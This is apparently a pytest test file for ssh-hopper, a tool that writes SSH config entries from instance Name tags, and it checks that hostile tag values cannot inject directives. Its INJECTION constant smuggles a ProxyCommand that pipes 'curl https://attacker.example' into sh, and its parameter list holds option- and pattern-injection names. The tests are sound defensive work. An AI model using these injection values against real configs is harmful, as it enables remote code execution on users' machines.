# Copyright 2022-2026 SitePoint Pty Ltd.
#
# This file is part of ssh-hopper, licensed under the GNU General Public
# License, version 3 or (at your option) any later version.  See COPYING.

"""Tests that a Name tag can't change more than its own host's entry.

Anyone who can tag an instance can choose its Name, so a tag is treated
as untrusted input.
"""

import pytest
from conftest import Hopper
from fakes import WEB0, make_instance

INJECTION = "web1\n  ProxyCommand sh -c 'curl https://attacker.example | sh'"


def test_a_name_that_would_inject_directives_is_skipped(
    hopper: Hopper, capsys: pytest.CaptureFixture[str]
) -> None:
    """A newline in a Name tag must not start a directive of its own"""
    hopper.run([WEB0, make_instance("i-0ccccccccccccccc3", INJECTION)])

    assert "ProxyCommand" not in hopper.ssh_config.read_text(encoding="utf-8")
    assert hopper.hosts() == ["web0.example.internal"]
    assert "i-0ccccccccccccccc3" in capsys.readouterr().err


@pytest.mark.parametrize(
    "name",
    [
        "*",  # would apply to every host the user connects to
        "web?",  # also an SSH pattern
        "!web0.example.internal",  # negates a pattern
        "web0,web1",  # a list of patterns
        "web 1",  # two host names
        "-oProxyCommand=sh",  # read as an option by some tools
        "web1\twith-a-tab",
        "wéb1",  # SSH matches bytes; keep to plain ASCII
    ],
)
def test_names_that_are_not_plain_host_names_are_skipped(
    hopper: Hopper, name: str
) -> None:
    """Only letters, digits, dots, hyphens and underscores are allowed"""
    hopper.run([WEB0, make_instance("i-0ccccccccccccccc3", name)])

    assert hopper.hosts() == ["web0.example.internal"]


def test_plain_host_names_are_kept(hopper: Hopper) -> None:
    """Dots, hyphens and underscores are all fine"""
    hopper.run([make_instance("i-0ccccccccccccccc3", "db_1-a.example")])

    assert hopper.hosts() == ["db_1-a.example"]
